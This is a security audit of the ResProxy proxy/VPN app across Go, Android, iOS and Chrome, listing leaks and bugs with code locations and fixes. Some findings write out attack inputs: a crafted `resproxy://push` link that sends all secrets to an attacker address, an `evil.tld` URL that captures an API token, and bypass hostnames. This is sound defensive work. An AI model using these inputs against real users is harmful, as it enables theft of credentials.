# ResProxy audit — December 2026

Audit of commit `6b15bfc` (main, 21 Dec 2026): bugs, edge cases, traffic leaks and security issues on all four
platforms. This file is the work list for the fixing pass.

## How to read this

- **Evidence labels.** `PROVEN` = a repro test in `docs/audit-2026-12/repros/` shows it (each test passes while the
  problem is present, so after a fix invert its assertions and move it into the real suite). `PROVEN-browser` = seen in
  real Brave with the built extension. `READ` = found by reading the code and re-checked against callers, not run.
- **Nothing was run on a phone.** Every Android service claim and every Swift tunnel-lifecycle claim is `READ`, even
  where the Go half is proven.
- **Paths** are repo-relative. Android Kotlin paths are under `android/app/src/main/java/dev/resproxy/`.
- **Running the repros.** Copy each file next to the package it names (the folder layout under `repros/go` mirrors
  `native/wgbridge`; `repros/ios/*.swift` go in `ios/ResProxyCore/Tests/ResProxyCoreTests/`; `repros/chrome/*.test.ts`
  in `chrome/test/`), then:
  - Go: `CGO_ENABLED=0 go test -run TestAudit -v ./internal/... ./cmd/resproxy-helper`
  - Swift: `swift test --filter AuditTests` (the three in `AuditCrashTests` trap on purpose: `AUDIT_CRASH=1`, one at a time)
  - Chrome: `npx vitest run test/audit-core.test.ts test/audit-tunnel.test.ts`; `browser-real.mjs` drives a real
    Chromium/Brave against a fake proxy (paths inside it need adjusting).
- Cross-platform rule from AGENTS.md applies: anything touching `shared/FORMAT.md` (push protocol, verdict rules,
  rule syntax) changes on every platform in one commit, vectors regenerated.

## Baseline: test suites

| Suite | Result |
|---|---|
| Go `vet` + `test ./cmd/... ./internal/...` | pass |
| Go `-race` | pass except `TestNativeMessaging` (see T1) |
| Chrome `tsc --noEmit`, vitest | pass (58) |
| Swift `swift test` | pass (112) |
| Android `testDebugUnitTest` | pass (127, 1 skipped) |

- **T1. `TestNativeMessaging` races under `-race`** — `native/wgbridge/cmd/resproxy-helper/helper_test.go:147-165`.
  The test reads its `bytes.Buffer` output while `go s.handle(req)` goroutines still write (it sleeps 100 ms instead of
  waiting). Test-only; fix by waiting for the two replies through a locked writer or a pipe. Until then the AGENTS.md
  race command can't include `./cmd/resproxy-helper`.

---

## Priority 1 — leaks and secret exposure (fix first)

### A1. `resproxy://push` link from a web page or chat → one tap sends every secret to an attacker (Android + iOS)
- **Where:** Android `AndroidManifest.xml:57-63` (VIEW + BROWSABLE, host `push`), `MainActivity.kt:104-110`,
  `ui/PushSection.kt:67-69, 155, 227-285`, `push/PushLan.kt:62-72` (`SocketLink.parse`). iOS
  `ios/App/ResProxyApp.swift` (`.onOpenURL`), `ios/App/PushViews.swift` (`sendQr`), `ResProxyCore/Push.swift`
  (`PushQrLink(link:)`), `ios/App/PushLan.swift` (`LanPushSend.connect(.qr)`).
- **What:** the pairing link carries the receiver's X25519 key, secret, display name and `host:port`s. It is trusted
  because "scanning it proves which device", but it is also accepted from any browser or messenger. Any IP literal is
  accepted, public ones included. The Push page defaults to "Everything", shows only the link's chosen name plus "no
  code needed", and sends on one tap with no destination shown. Android never clears `IncomingPushLink.qr`.
- **Scenario:** a page links `resproxy://push?v=1&n=Alex%27s%20iPhone&k=<attacker key>&s=…&a=203.0.113.9:47332`. One
  tap on Push sends proxy logins, ISP/mobile lists, API tokens, VPN profiles with private keys, the Mullvad number,
  reputation keys and the tailnet auth key, sealed to the attacker's key, from the real IP (the app is outside its own
  VPN). On iOS with the kill switch on, `includeAllNetworks` probably blocks the off-tunnel connection; exposed with it
  off, in light Direct and in a pause.
- **Evidence:** iOS core `PROVEN` (`AuditTests.testPushLinkAcceptsPublicAddress`); Android and both UIs `READ`, code
  re-checked.
- **Fix:** accept only private / link-local addresses in `a=` (ideally on a subnet the device is on); for links that
  arrive from outside (intent / `onOpenURL`, as opposed to the in-app scanner) require a confirmation naming the
  address and what is sent; never default to "Everything" there; clear the pending link after one send or on leaving
  the page; consider dropping BROWSABLE for `push`. Update `shared/FORMAT.md` → QR pairing.

### A2. iOS: the gate stays open across in-process reconnects, and a failed IP lookup never closes it
- **Where:** `ios/Tunnel/TunnelController.swift:1013-1033` (`teardown`), `:1117`, `:1133-1147`, `:1660-1680`
  (`runCheck` catch); Go `cmd/resproxy-helper/proxy.go` (`stopAll`, `startChain` don't touch the gate).
- **What:** `teardown()` sets Swift's `gateOpen = false` but never sends `gate {open:false}`; the only `gate` calls
  are in `startUpstream` (re-open), `blockTraffic` and `allowTraffic`. After any `connect()` in the same extension
  process (retry, pause ending, light ↔ full, LAN-bypass change, reconnect after failed repairs) the new chain carries
  apps' traffic before its exit IP is checked. Normally `runCheck` closes it a few seconds later (`ip != cleanIp`), but
  if `exitIp()` throws on a non-warn-only chain the catch sets "traffic blocked, retrying" and returns without
  `blockTraffic()`: the gate stays open indefinitely while the status says blocked.
- **Evidence:** Go half `PROVEN` (`TestAuditGateStaysOpenAcrossStopAndNewChain`); Swift half `READ`, re-checked (grep
  of `"gate"` calls). Breaks invariant 3.
- **Fix:** close the Go gate in `teardown` (or in `stopAll` / `startChain` for the iOS build) and call
  `blockTraffic()` in the `exitIp` failure path.

### A3. Android proxy-only mode: no TUN when the first connect fails, status says "traffic blocked"
- **Where:** `vpn/ProxyVpnService.kt:568-579`, `:489-497`.
- **What:** in PROXY_ONLY the order is `startChain(); startUpstream(p); if (!full) tun = buildTun(...)`. An exception
  before `buildTun` (no network yet → `UnknownHostException`, `chainBroken`, exit node not ready, engine start) goes to
  `onProxyFailure`, which with the kill switch reports PROXY_DOWN "traffic blocked"; `connect()`'s `finally` restores
  `oldTun`, which is null on a fresh start. Apps go direct with the real IP for as long as the upstream can't be
  built, e.g. after a reboot or an alarm restart.
- **Evidence:** `READ`, re-checked. Breaks invariants 1 and 4. Full-tunnel mode is fine (TUN first).
- **Fix:** start `systemProxy` first with a null/swappable upstream (as `LocalSocksServer` does), build the TUN, then
  start the upstream; `restartUpstream` then no longer rebuilds the TUN.

### A4. Chrome: extension reload or update while connected drops the proxy; traffic goes direct
- **Where:** `chrome/src/background/main.ts:35-41, 55-66`, `tunnel.ts:152-171` (`resume`).
- **What:** a reload clears `chrome.storage.session`, so the phase restores as DISCONNECTED; `resume(false)` takes the
  cleanup branch (`clearProxy`, `openGate`, WebRTC off) and only auto-connects on browser startup. `wasConnected` stays
  true. The dev auto-reload (`build.json`) triggers this on every build copied to the unpacked folder; store or manual
  updates do too.
- **Evidence:** `PROVEN-browser` and harness test `extension reload / update…` (`audit-tunnel.test.ts`). Breaks
  invariants 4 and 5; contradicts the comments at `main.ts:39, 49`.
- **Fix:** in `resume()`, treat "no session runtime but `settings.wasConnected`" as connected and `connect()` (which
  closes the gate and sets the blackhole PAC first); clear the proxy only when `wasConnected` is false.

### A5. Chrome: the gate doesn't hold for sites with a service worker
- **Where:** `chrome/src/background/browser.ts:63-66` (`excludedTabIds: [TAB_ID_NONE]`).
- **What:** the exemption meant for the extension's own checks covers every tab-less request, including page service
  workers' fetches; navigations answered by a site's SW never reach the main-frame redirect either. With a BAD IP,
  a running check or PROXY_DOWN, SW-controlled sites keep loading through the unchecked IP.
- **Evidence:** `PROVEN-browser` (tab fetch blocked; SW fetch, SW-site XHR and SW-site navigation went through).
- **Fix:** drop `excludedTabIds`; block all resource types and add a higher-priority allow rule with
  `initiatorDomains: [chrome.runtime.id]` for the worker's own requests.

### A6. Chrome "Only these sites" mode: IP check and probe run on the real IP
- **Where:** `chrome/src/core/pac.ts:64`, `tunnel.ts:720-752` (`probe`, `exitIp`), `:777-811`.
- **What:** the worker's fetches obey the PAC; in ONLY_SELECTED the probe host, IP-echo hosts and reputation APIs are
  unlisted → DIRECT. "Exit IP" shows the home IP, the gate is decided on the home IP's reputation, the listed sites
  use a proxy IP that was never checked, a dead proxy is never noticed in direct mode, and the home IP is sent to
  reputation services. Same in EXCEPT_SELECTED if an echo host is listed.
- **Evidence:** PAC `PROVEN` (`audit-core.test.ts`); fetch path `READ`.
- **Fix:** always-PROXY list in the PAC for the extension's check hosts; in helper mode use the helper's
  `fetch {proxy:true}` for probe and echo.

### A7. A check already in flight reopens the gate after a session switch or rebuild (Android, iOS, Chrome)
- **Where:** Android `vpn/ProxyVpnService.kt:1495-1570` (`allowTraffic` at 1519 / 1552 / 1565) vs `:878-909`,
  `:1137-1151`; iOS `TunnelController.swift:636-684`, `:934-960`, `:1684-1703`; Chrome `tunnel.ts:826, 863-871` vs
  `:534-556, 608-658, 1027-1033, 1084-1105`.
- **What:** New IP / dead-exit switch / settings rebuild call `blockTraffic()` but don't cancel or invalidate the
  running check. When its reputation calls return it calls `allowTraffic(oldIp)` and the new, unchecked session
  carries traffic until the next check's IP lookup closes the gate again. About 1–3 s for residential; on Android's
  mobile rotation (`rotateMobile` sleeps 15 s before the new check) the whole modem IP change; on Chrome with a
  WireGuard rebuild the whole rebuild. Android `repair()` (`:1209-1247`) never closes the gate at all. iOS:
  `Bridge.call` runs on a concurrent queue, so an open and a close issued together have no guaranteed order.
- **Evidence:** Chrome `PROVEN` (harness: `gate.close → … → gate.open → proxy.set`); Android and iOS `READ`.
- **Fix (same on all three):** a generation counter bumped in `blockTraffic()` (or on every session / upstream
  change); the check captures it and `allowTraffic(ip, gen)` is a no-op when stale. iOS: make gate calls serial.

### A8. LAN / Bluetooth push: the code doesn't authenticate the sender, and the preview hides what redirects traffic (Android + iOS)
- **Where:** Android `push/PushSession.kt:143-179`, `push/PushLan.kt:84` (wildcard bind), `ui/PushSection.kt:379-431`,
  `data/Push.kt:97-173`; iOS `ResProxyCore/Push.swift` (`PushReceiverSession.handle`, `Push.summary`,
  `Push.warnings`, `mergeSettings`), `App/PushModel.swift` (`own: nil`), `App/PushViews.swift`.
- **What:**
  - The 6-digit code is a hash of the two public keys: it protects the sender from a man in the middle, but a custom
    client just skips it and sends the `data` frame; the receiver accepts, replies `ok` and doesn't count a failed
    guess. The preview title is the payload's own `from`.
  - The preview omits the dangerous fields: Connection hides `connection.gateways` (the host the proxy login is sent
    to); Chains shows names only (a pushed chain with the active chain's id replaces it); Rules shows a count (a
    DIRECT rule exposes the real IP); DNS shows a count and mode.
- **Scenario:** Accept configs open on café Wi-Fi. An attacker connects first and pushes `parts=[CONNECTION]`,
  `from` = the user's own device name, `gateways[IPROYAL] = attacker:1080`. The user sees "Settings from Pixel 8 ·
  Connection: SOCKS5" and taps Apply; the next rebuild sends the proxy username and password to the attacker.
- **Evidence:** iOS `PROVEN` (`testRogueSenderNeedsNoCode`, `testConnectionPushRedirectsGatewaySilently`,
  `testRulesAndDnsPreviewsShowOnlyCounts`); Android `READ`.
- **Fix:** make the code a receiver-side secret the sender must prove (HMAC under the session key over a code the
  receiver displays, or a PAKE), or require an Accept tap on the receiver before the payload is delivered; label
  LAN/Bluetooth senders unverified and show the transport peer; list gateway overrides, active-chain changes, DIRECT
  rules, DNS addresses and the tailnet server in the preview and in `warnings`. Bind the LAN listener to Wi-Fi only.
  `shared/FORMAT.md` → Config push and vector `push-lan.json` change with it.

### A9. Tailnet dial falls through to a plain OS socket for a 100.64/10 address tsnet no longer routes
- **Where:** `native/wgbridge/internal/tailnet/tailnet.go:750-756` (`dialPeer`), `push.go:268` (`probePush`).
- **What:** the `viaTailnet` check is skipped for addresses in 100.64/10 / the ULA, and `srv.Dial` falls back to
  `net.Dialer` when `UseNetstackForIP` is false. `n.addrs` is a cache: a device removed from the tailnet stays in it
  until the next refresh (250 ms … 15 s). In that window a connection to its address leaves through the app's own
  socket (outside the VPN) to a CGNAT address on the carrier or Wi-Fi network. A subnet route containing CGNAT (C2)
  makes this permanent for all of 100.x. `FindPushTargets` probes the same way, so whatever answers the hello at that
  address is listed as a push target under the real device's name.
- **Evidence:** `PROVEN` (`TestAuditStaleCgnatGoesToOS`: `OpError.Op="dial"`, the std dialer).
- **Fix:** in `dialPeer` and `probePush` require `UseNetstackForIP(ip)` for every target and dial with
  `NetstackDialTCP`, as `DialExit` does; never `srv.Dial`.

### A10. Tailnet names go to the proxy or the LAN while the node is starting or restarting (iOS + Android)
- **Where:** `native/wgbridge/cmd/resproxy-helper/tailnet.go:43-50` (`tailnetDown.matches` = IP range only), used at
  `socks.go:248`; Android `net/Tailnet.kt:340-343` (`Tailnet.Down.matches = inRange(host)`), chosen in
  `vpn/TailnetController.kt:127-131`.
- **What:** AGENTS.md promises reply 4, "never the proxy", while the tailnet is enabled but not running. That holds
  for IP literals only. During every start, debounced restart, watchdog restart, failed-start retry (up to 2 min) and
  crash-guard wait (2 / 4 / 8 min) a MagicDNS or bare device name falls through: the provider's proxy receives
  `CONNECT nas.tailXXXX.ts.net:443` (tailnet and device names disclosed), and with LAN bypass a bare `nas` is
  resolved by the network's DNS and dialled directly if private.
- **Evidence:** iOS relay `PROVEN` (`TestAuditTailnetNamesReachProxyWhileNodeIsDown`); Android `READ`, re-checked.
- **Fix:** give the "down" route the last known MagicDNS suffix and peer names (iOS has them in `tailnet.json`;
  Android can keep them in the controller) and refuse those too.

---

## Priority 2 — bugs that break protection, stability or correctness

### Go engine and relay

- **B1. Target failures count as chain failures when the chain doesn't end in a proxy.**
  `internal/chain/chain.go:262-298` (`dialAuto`, `exitDial`); consumers `internal/front/front.go:166-179`,
  `cmd/resproxy-helper/proxy.go:339-352`. With a VPN or exit node last (or no hops) a closed port, dead IP or
  NXDOMAIN comes back raw, so Android's front answers `0x80` (→ `ChainException`, `health.failure`) and iOS counts
  `connFails`: a healthy chain is repaired and every connection dropped, repeatedly, when one app retries two dead
  hosts. `PROVEN` (`TestAuditTargetFailuresCountAsChainFailuresWithoutAProxy`,
  `TestAuditClosedPortIsReportedAsHopFailure`). Fix: in `chain.Dial`, map clear target errors (refused, reset,
  no-route, `DNSError.IsNotFound`) to `RefusedError` when the last hop isn't a proxy.
- **B2. `fetch` replies can exceed Chrome's 1 MiB native-message limit and the iOS memory budget.**
  `cmd/resproxy-helper/misc.go:103` (16 MiB cap), `main.go:147-156`. A host → extension message over 1 MiB makes
  Chrome drop the port, the helper exits and the tunnel goes with it. The Mullvad relay list fetched this way
  measured 752,942 bytes on the audit day, 828,259 as a reply message (79 % of the limit, growing). On iOS a 16 MiB
  body is held several times over in an extension killed near 50 MB. `PROVEN`
  (`TestAuditFetchReplyExceedsNativeMessagingLimit`). Fix: per-caller cap (≈256 KB for checks), a coded error when
  over, chunk or pre-filter the relay list.
- **B3. No lifecycle lock in the helper's `state`: overlapping `start` / `chain` leak a listener and a chain.**
  `cmd/resproxy-helper/proxy.go:75-99, 132-147`; `main.go:143` runs each request in its own goroutine (so a `stop`
  sent before a `start` can also run after it). With a VPN hop the leaked chain is a second WireGuard device on the
  same key (the "one key, one tunnel" hang). `PROVEN` (`TestAuditConcurrentStartsLeakListenerAndChain`: 141–199 of
  400 proxies still accepting after `stopAll`). Whether callers ever overlap wasn't verified. Fix: a lifecycle mutex
  like `tsLife`, lifecycle commands handled in arrival order.
- **B4. One unparsable rule entry disables the whole rule table, silently (iOS).**
  `cmd/resproxy-helper/rules.go:96-99` rejects the whole `rules` command if any entry containing `/` isn't a CIDR;
  `ios/Tunnel/RuleRunner.swift:54` only logs; `ios/App/RulesViews.swift:92-98` keeps `example.com/login`. Existing
  Blocked / chain rules stop applying after the next start. Go `PROVEN` (`TestAuditOneBadMatchRejectsWholeRuleTable`).
  Fix: strip paths / drop bad entries in the editor and `rulePlan()` (all platforms, plus `rules.json` vector), skip
  bad entries in Go, surface the error in the rules status.

### Tailnet (Go)

- **C1. Bare names go to devices shared in from other tailnets; on a clash the winner is random.**
  `internal/tailnet/tailnet.go:567-575, 599-610`. Every peer gets its first DNS label as a bare name whatever its
  suffix, and "first wins" iterates a Go map. With an own `nas` and a shared-in `nas`, `ssh nas` reaches the foreign
  device on part of the refreshes; the same table answers light-tunnel DNS. `PROVEN` (`TestAuditShortNameHijack`:
  350 own / 50 foreign of 400). Fix: bare names only for peers under the own MagicDNS suffix (not `ShareeNode`),
  sorted iteration.
- **C2. Subnet-route filter accepts public, loopback, link-local and CGNAT-containing prefixes.**
  `internal/tailnet/tailnet.go:504-515` (`subnetRoute`). Accepted: `0.0.0.0/1 8.8.8.8/32 100.0.0.0/8 127.0.0.0/8
  169.254.0.0/16 224.0.0.0/4 ::/1 fe80::/10`. An approved public route takes IP-literal connections around the gate
  and the proxy, the apps add it to the TUN, and `ExitReady` / `DialExit`'s routed check turn true for addresses in
  it while the exit node is down. Needs a tailnet admin or Headscale to approve the route: a policy gap, not a remote
  attack. `PROVEN` (`TestAuditPublicRoutes`). Fix: reject non-global-unicast prefixes and anything containing
  100.64/10 or the ULA; decide explicitly on public prefixes (refuse by default or a setting); for the exit check
  require the routing peer to be the exit node.
- **C3. Every connection to a tailnet-looking target that isn't a device triggers a full, unthrottled refresh.**
  `internal/tailnet/tailnet.go:739-746`. 300 refused dials with one peer: 37–44 MB allocated, goroutines 201 → 504;
  with the Mullvad add-on each refresh serialises hundreds of peers, inside the iOS extension's 50 MB. Any app or web
  page can cause it. `PROVEN` (`TestAuditRefreshStorm`; not measured with a large peer list). Fix: one refresh in
  flight, at most one per second; skip for IP literals when the netmap is fresh.

### Android

- **D1. Local listeners accept any app on the device.** `net/LoopbackServers.kt:232-238` (replies `05 00` to anything),
  `vpn/ProxyVpnService.kt:1074` (ungated `httpProxy`), `:1094` (`HevConfig.build(…, null, null)`),
  `vpn/RuleRunner.kt:131`. All bind 127.0.0.1, but an app excluded from the VPN can scan loopback and reach tailnet
  peers and subnet routes as this node, use the proxy while the gate is closed through the ungated check proxy, use
  rule chains and DIRECT rules, and exhaust threads (no handshake timeout). `READ`. Fix: random user/pass per relay
  start (hev's config already supports it), a random `Proxy-Authorization` token on the app's own `LocalHttpProxy`
  instances, a handshake `soTimeout`; the proxy-only system proxy can't be authenticated — document that.
- **D2. Reputation verdict fails open (all platforms share the rule).** Android `reputation/Dnsbl.kt:20-23` maps
  every `UnknownHostException` (NXDOMAIN, but also timeout / SERVFAIL / no DNS) to "not listed, ok";
  `ReputationAggregator.kt:45-48` returns CLEAN when any source is `ok` and nothing is negative. If the HTTP sources
  fail (free-tier limits under unlimited auto-rotation), four failed DNSBL lookups give CLEAN on zero evidence.
  Chrome `PROVEN`: ip-api.com alone answering gives CLEAN. The echoed exit IP isn't validated as an IP (Android
  `body.trim()`; Chrome `parseEcho` accepts `dead`). Fix: tell NXDOMAIN from failure (rcode, or a control query that
  must list), require at least one non-DNSBL / abuse-capable source for CLEAN, validate the echo. This is
  `shared/FORMAT.md` → verdict rules: all platforms + vectors.
- **D3. Site rules aren't in force until the first asynchronous `rules.apply()` finishes.**
  `vpn/RuleRunner.kt:68, 85-117`, `vpn/ProxyVpnService.kt:1088, 986`. After every connect `matcher == null` means "no
  rules" while `apply` may wait up to 30 s on the Mullvad API or the tailnet lock; the gate can open in 1–2 s with a
  cached report. A "bank.example → Blocked / chain B" rule is bypassed through the active chain meanwhile. `READ`,
  medium confidence. Fix: set the matcher synchronously before the relay accepts (chain targets are already refused
  while their gate is missing).

### iOS

- **E1. Numbers from the network can trap the packet tunnel.** `ResProxyCore/Reputation.swift:118-126` (`Int(d)`),
  `Providers.swift:157, 283, 383` (`Int64(….rounded())`). A finite value beyond Int range (`1e300`) from a reputation
  or provider API is a Swift runtime trap in the extension; it can loop if the value persists. `PROVEN`
  (`AuditCrashTests`). Fix: `Int(exactly:)` or clamp.

### Chrome

- **F1. Incognito windows go direct while the badge says ON.** `background/browser.ts:9-12`. Without "Allow in
  Incognito" Chrome applies none of the extension's proxy, DNR or WebRTC settings there. `PROVEN-browser`. Fix: check
  `isAllowedIncognitoAccess()` at connect and show a persistent warning with a link to the extension's page.
- **F2. Reconnect paths treat a config error as final and clear the proxy with the kill switch on.**
  `tunnel.ts:189-192, 209` via `guard()` / `resume()` / `repair()`. E.g. a worker restart in helper mode where the
  helper doesn't answer `hello`, or `loadSecrets()` swallowing a decrypt error (`store.ts:99`) → ERROR, PAC cleared,
  direct. AGENTS.md's `proxyJustTurnedOn` rule exists on Android only. `PROVEN` (harness). Fix: a "user initiated"
  flag on `connect()`; otherwise PROXY_DOWN + blackhole PAC + retry; `loadSecrets` must tell "no blob" from "can't
  decrypt".
- **F3. Browser start with auto-connect: the top-level `resume(false)` can remove the gate `connect()` just closed.**
  `main.ts:34, 66`, `tunnel.ts:163-170` (cleanup branch runs outside the lock). `PROVEN` in the harness for close
  timing (within about two API round trips), not reproduced in a real browser. Fix: run the cleanup inside `locked()`
  and re-check state; don't call `resume(false)` at top level when `onStartup` will fire.
- **F4. Gate LAN / split allow rules are wrong both ways.** `browser.ts:39-45, 68-75`. (a) LAN regexes are unanchored
  prefixes: `10.evil.com`, `localhost.evil.com`, `192.168.evil.com` pass a closed gate (the PAC still proxies them,
  so through the unchecked IP). (b) Allow rules have no `resourceTypes`, so they never match `main_frame`: routers
  and split-excluded sites can't be opened while the gate is closed. Both `PROVEN-browser`. Fix: anchor to full
  dotted quads / `localhost` + `(:|/|$)`; add `resourceTypes` including `main_frame`.
- **F5. `blocked.html` corrupts or never follows the continue URL.** `ui/blocked.ts:4` decodes the hash, but the
  redirect inserts the URL raw. Encoded parameters are re-split (breaks OAuth and payment returns) and a lone `%`
  throws at load, leaving the tab on "Waiting…". `PROVEN`. Fix: use `location.hash.slice(1)` unchanged.
- **F6. Chains with an exit-node hop from phone backups are silently flattened to a bare proxy.**
  `core/models.ts:575-582`; nothing in `src/background` reads `chains`. `[EXIT, PROXY]` becomes a direct connection
  to the proxy, which then sees the real IP (the invariant-6 situation). `PROVEN`. Fix: refuse to connect, or warn
  prominently, when the active chain has a hop Chrome can't build.

### Cross-platform

- **G1. The IPRoyal API token is sent to any URL that contains a substring.** Android `provider/Providers.kt:284-291`
  (`IPROYAL_ROTATE in u`), Chrome `core/providers.ts:230` (`url.includes(…)`), used at `tunnel.ts:584-588`. A rotate
  link from a pasted or imported list such as `https://evil.tld/?x=apid.iproyal.com/v1/reseller/orders/4g/rotate-ip/`
  receives `X-Access-Token: <apiToken2>` (a reseller-API token) on New IP or auto-rotate. Chrome `PROVEN`, Android
  `READ`. iOS sends a plain GET without the token. Fix: compare the parsed host (`apid.iproyal.com`), `https`, and
  the path prefix; attach the token only for proxies of the IPRoyal account.
- **G2. `importChain` swaps a Mullvad VPN hop for the link's WireGuard profile (Android; check iOS).**
  `data/Imports.kt:104-110`. `shareChain` attaches a profile only for an imported-profile hop, but `importChain`
  rewrites any VPN hop when `vpnProfile != null`. The preview says "VPN: Mullvad se" while the saved chain tunnels
  the (plaintext SOCKS5) proxy login through the link author's server. `READ` with a concrete unit-test input:
  `importChain(ChainShare(chain = [vpn("mullvad:se"), proxy(IPROYAL)], vpnProfile = …))` → expected hop
  `mullvad:se`, actual `wg:<new id>`. Fix: apply the profile only to an `Imported` hop; show hops as they'll be
  saved. iOS preview also hides the profile's endpoint and `chain.tailnet`.

---

## Priority 3 — lower-risk issues and hardening

### Go engine and relay
- **H1.** `internal/chain/dns.go:101-138`: first DNS server dead + second answers "no records" is reported as a hop
  failure (feeds B1's repair logic). `PROVEN`. Prefer `errNoSuchHost` once any server answered.
- **H2.** `internal/chain/chain.go:212-220`, `dns.go:73-89`: `SetProxy` leaves the resolver's DoH connection on the
  old session; DNS keeps using the old exit IP, and hangs 15 s if that exit is dead. `PROVEN`. Close the resolver's
  connections in `SetProxy`.
- **H3.** `internal/chain/dns.go:93-139`: chain DNS lookups aren't coalesced or limited (50 parallel lookups → 50
  connections; the burst shape that killed the iOS extension in light mode). `PROVEN`. Singleflight + small semaphore.
- **H4.** `internal/front/front.go:228-232`: upstream connections outlive the client and a replaced chain (no 30 s
  drain rule as in the helper's `pipeCounted`). `PROVEN`. Track and close `up` in `SetNamed`.
- **H5.** SOCKS5 domains pass unvalidated into the HTTP upstream's `CONNECT` line (`front.go:307-316`,
  `socks.go:212-221`, `upstream.go:174-179`): CR LF injects headers into the request the provider gets (no credential
  leak found). `PROVEN`. Refuse hosts with bytes ≤ 0x20 / 0x7f / empty.
- **H6.** `cmd/resproxy-helper/speedtest.go:66, 85, 109`: ignored `NewRequest` error → nil-pointer panic on a bad
  base URL (kills the iOS tunnel; not reachable today, Swift never passes `base`). `PROVEN`.
- **H7.** Unbounded header reads: `upstream.go:185`, `chain.go:325` (`http.ReadResponse`), `proxy.go:312`
  (`http.ReadRequest` before auth). `READ`. Wrap in a 64 KB `LimitedReader`.
- **H8.** Fail-open defaults: `front.Start("", "")` and the iOS relay accept empty credentials (`front.go:280-281`,
  `socks.go:164`; `PROVEN`, callers pass random values today); a `chain` / `ruleChain` / `nativeStart` request with a
  missing or misnamed `hops` decodes to a valid direct chain (`main.go:200-213`, `engine.go:80-88`; same class as the
  `id` / `cmd` envelope bug). Refuse empty credentials; require an explicit `"direct": true`.
- **H9.** `proxy.go:364` logs failed `CONNECT <host>` to `helper.log`, created 0644 in a 0755 folder
  (`main.go:90-97`); `authorized()` accepts an empty token if `start` is ever called with one. `READ`.

### Tailnet and control RPC
- **I1.** The node can dial itself and WhoIs calls it an own device (`share.go:102, 126-149`, `push.go:182, 194`): a
  local app can queue a share or an `Own=true` push through the TUN, suppressing the "not your device" warning.
  `PROVEN`. Reject the node's own IPs / `Self.ID` in `ownDevice`.
- **I2.** Push listener: no connection cap (40 connections × 1 MB parked for 30 s, `PROVEN`), and the 3-item queue
  lets a non-own sender evict a real push (`push.go:142-191`). `LimitListener(ln, 4)`; never evict an own push.
- **I3.** "Connection refused" from a reachable peer counts toward the dial watchdog (`tailnet.go:756-764`): an app
  polling closed ports on two devices can make iOS restart the node every 10 min. `PROVEN`.
- **I4.** The push window closes on a Go timer only (`push.go:98-105`); the monotonic clock stops in device sleep, so
  a 10-minute window can stay open for hours. `READ`. Check wall-clock `until` in `servePush`.
- **I5.** State file written without fsync and no recovery from a damaged file except "Remove this phone"
  (`store.go:88-103`). `READ`.
- **I6.** `internal/control/control.go:88-93` vs `:324-330`: `role()` takes the first matching pin, `Next()` any
  entry (no escalation today; unify). `:225`: the 256-receipt cap is global, so one client can lock out the others
  for 10 min. `scripts/pair-control.py:41`: any read failure is treated as "no policy" and the next `pair` rewrites
  the file with only the new pin; `:64` bare `KeyError` on a policy without `clients`. tsnet's "go to: <AuthURL>"
  line reaches logcat and the diagnostics tail. All `READ`.

### Android
- **J1.** `net/TrafficGate.kt:38-40, 61`, `Upstream.kt` `encodeAddress`, `Resolver.kt:42, 74`: `isIpLiteral` is true
  for anything with `:` or for `999.1.1.1` and hands it to `InetAddress.getByName` → system DNS lookup outside the
  VPN, and a private answer is dialled directly. Unit test: `isIpLiteral("x:y.example.com")` should be false. Parse
  numerically only.
- **J2.** Disconnect works from the lock screen (QS tile `vpn/SystemHooks.kt:50-58`, notification actions). Use
  `unlockAndRun`.
- **J3.** `chainBroken` isn't cleared by `reloadChain()` when the new chain has no VPN hop
  (`ProxyVpnService.kt:787-817, 1045-1047`): wrong error for a few seconds, fail-closed.
- **J4.** `launchCheck` reads `noProxy` / `warnOnly` from live settings rather than what was built
  (`:1526-1530, 1549`): a Re-check within the 1.5 s settings debounce can open the gate on the old upstream. Turning
  `recheckOnConnect` on or tightening `rotateThreshold` while connected triggers no re-check.
- **J5.** `vpn/KeepAlive.kt:50`: `ensureRunning` requires `autoConnect`, so with it off a killed process isn't
  restarted and traffic goes direct silently. Contradicts invariant 5 as written: gate only boot / update on the
  setting, or document.
- **J6.** `push/PushSession.kt:45-53, 148-158`: a peer dripping one byte per 14 s before `commit` holds the single
  session for the whole window without tripping `MAX_FAILED`. Total deadline per handshake step.
- **J7.** Privacy: apps' destination hostnames reach `diag.log` / logcat via `RelayHealth.lastError`
  (`LoopbackServers.kt:190`, `ProxyVpnService.kt:1360, 1391`); `http://ip-api.com` is called in cleartext from the
  real IP (links real IP to exit IP on-path; all platforms).

### iOS
- **K1.** `TunnelController.swift:999-1011`: `onProxyFailure` with the kill switch off runs `teardown` +
  `capture:false` outside the lock; a worker cancelled by a concurrent `connect()` can tear that connect down. `READ`.
- **K2.** `Reputation.swift:236-252`: Spamhaus answers judged by last octet without requiring `127.x`; a resolver
  that answers every name makes every IP BAD → endless rotation. `PROVEN`.
- **K3.** `Tailnet.routesOffLocal`: a local network wider than an accepted subnet route (hotspot on 10.0.0.0/8, route
  10.1.0.0/16) removes the route, so those addresses go to the local network. `PROVEN` for the function. Only
  subtract local networks the route covers.
- **K4.** `Tailnet.swift:250-253`: `Cidr("")` traps. `PROVEN`; only reachable with an empty route string from Go.
- **K5.** A captured `qr` push frame replays within the QR window (re-shows the same preview). `PROVEN`. Remember
  sender keys per window (Android: same behaviour by reading).
- **K6.** `ios/Shared/Intents.swift`: no `authenticationPolicy`; Pause (up to 24 h on the real IP), Disconnect and
  chain switch may run from a locked phone. `READ`, not confirmed on a device.
- **K7.** `Store.swift` / `Tailnet.swift`: `settings()` returns defaults when the file is unreadable and
  `updateSettings` then writes defaults + the change; the lock is per process (app, tunnel, widget can lose each
  other's read-modify-write); `tailnetStateKey()` makes a new key on any Keychain read failure, orphaning the node
  state. `READ`.
- **K8.** `Native.swift` `Hev.stop` waits 3 s on the main thread, then forgets a still-running hev thread whose late
  exit can look like "hev died". `READ`.
- **K9.** Backup `iter` has no upper bound (`Backup.swift`; Chrome `core/backup.ts:84`; Android self-DoS likewise): a
  crafted file hangs the import in PBKDF2.
- **K10.** Unverified note: `importPayload` with a backup lacking a Mullvad number drops the local account without
  removing its device from Mullvad.

### Chrome
- **L1.** `tunnel.ts:300`: the proxy auth cache is only cleared when `prevProxyHost` is set, and `teardown()` resets
  it; after disconnect → change session → connect Chrome may keep sending the old session's credentials. `READ`.
- **L2.** `core/pac.ts:37`: `.fritz.box` treated as LAN, but `.box` is a public TLD → `tracker.fritz.box` goes
  DIRECT. `PROVEN`. Only the bare name.
